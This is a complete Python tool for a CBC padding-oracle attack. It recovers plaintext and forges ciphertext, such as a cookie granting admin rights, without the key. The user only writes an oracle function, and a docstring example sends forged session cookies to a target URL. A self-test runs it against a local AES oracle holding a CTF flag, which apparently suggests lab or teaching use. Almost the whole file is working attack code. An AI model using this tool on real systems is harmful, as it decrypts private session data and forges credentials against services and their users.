#!/usr/bin/env python3
"""CBC padding-oracle attack (PKCS#7): decrypt any ciphertext and forge any plaintext.

You write ONE function: oracle(ciphertext_bytes) -> True if the server accepted the padding
(any observable difference: status code, error text, timing).

    python3 padding_oracle.py        # self-test against a local AES oracle (needs pycryptodome)

Use:
    from padding_oracle import decrypt, encrypt
    pt = decrypt(oracle, iv + ct, block=16)             # first block is treated as the IV
    forged = encrypt(oracle, b'{"admin":true}', 16)     # returns iv + ct that decrypts to it
"""
import sys
from concurrent.futures import ThreadPoolExecutor


def _intermediate(oracle, block, bs, workers=1):
    """Recover D(block) byte by byte using a forged previous block."""
    inter = bytearray(bs)
    for pos in range(bs - 1, -1, -1):
        pad = bs - pos
        prefix = bytearray(bs)
        for j in range(pos + 1, bs):
            prefix[j] = inter[j] ^ pad

        def ok(g, pos=pos, prefix=prefix, pad=pad):
            forged = bytearray(prefix)
            forged[pos] = g
            if not oracle(bytes(forged) + block):
                return False
            if pad == 1 and pos > 0:
                # rule out "…\x02\x02" style false positives: change the byte before it
                forged[pos - 1] ^= 0xFF
                return oracle(bytes(forged) + block)
            return True

        found = None
        if workers > 1:
            with ThreadPoolExecutor(workers) as ex:
                for g, hit in zip(range(256), ex.map(ok, range(256))):
                    if hit:
                        found = g
                        break
        else:
            for g in range(256):
                if ok(g):
                    found = g
                    break
        if found is None:
            raise RuntimeError(f"no valid padding found at byte {pos}: oracle is not behaving as a padding oracle")
        inter[pos] = found ^ pad
        print(f"\r    byte {bs - pos:2d}/{bs}", end="", file=sys.stderr, flush=True)
    print(file=sys.stderr)
    return bytes(inter)


def unpad(b):
    n = b[-1]
    return b[:-n] if 1 <= n <= len(b) and b.endswith(bytes([n]) * n) else b


def pad(b, bs):
    n = bs - len(b) % bs
    return b + bytes([n]) * n


def decrypt(oracle, data, block=16, workers=1):
    """data = IV || C1 || C2 ... Returns the unpadded plaintext."""
    blocks = [data[i:i + block] for i in range(0, len(data), block)]
    out = b""
    for i in range(1, len(blocks)):
        print(f"[*] block {i}/{len(blocks) - 1}", file=sys.stderr)
        inter = _intermediate(oracle, blocks[i], block, workers)
        out += bytes(a ^ b for a, b in zip(inter, blocks[i - 1]))
    return unpad(out)


def encrypt(oracle, plaintext, block=16, workers=1):
    """Forge IV || CT that the server will decrypt to `plaintext` (no key needed)."""
    pt = pad(plaintext, block)
    blocks = [pt[i:i + block] for i in range(0, len(pt), block)]
    cur = bytes(block)                       # arbitrary last ciphertext block
    out = [cur]
    for p in reversed(blocks):
        inter = _intermediate(oracle, cur, block, workers)
        cur = bytes(a ^ b for a, b in zip(inter, p))
        out.insert(0, cur)
    return b"".join(out)


# ---------------------------------------------------------------- EDIT: real target
def oracle(ct):
    """Example:
        import base64, requests
        r = requests.get(URL, cookies={"session": base64.b64encode(ct).decode()})
        return "PaddingException" not in r.text and r.status_code != 500
    """
    raise NotImplementedError


def _selftest():
    import os
    from Crypto.Cipher import AES
    key = os.urandom(16)
    calls = [0]

    def local_oracle(data):
        calls[0] += 1
        iv, ct = data[:16], data[16:]
        pt = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
        n = pt[-1]
        return 1 <= n <= 16 and pt.endswith(bytes([n]) * n)

    secret = b'{"user":"guest","flag":"CTF{p4dd1ng_0r4cl3}"}'
    iv = os.urandom(16)
    ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(secret, 16))
    got = decrypt(local_oracle, iv + ct)
    assert got == secret, got
    forged = encrypt(local_oracle, b'{"user":"admin"}')
    back = unpad(AES.new(key, AES.MODE_CBC, forged[:16]).decrypt(forged[16:]))
    assert back == b'{"user":"admin"}', back
    print(f"self-test OK: decrypted {got!r}, forged {back!r} ({calls[0]} oracle calls)")


if __name__ == "__main__":
    _selftest()
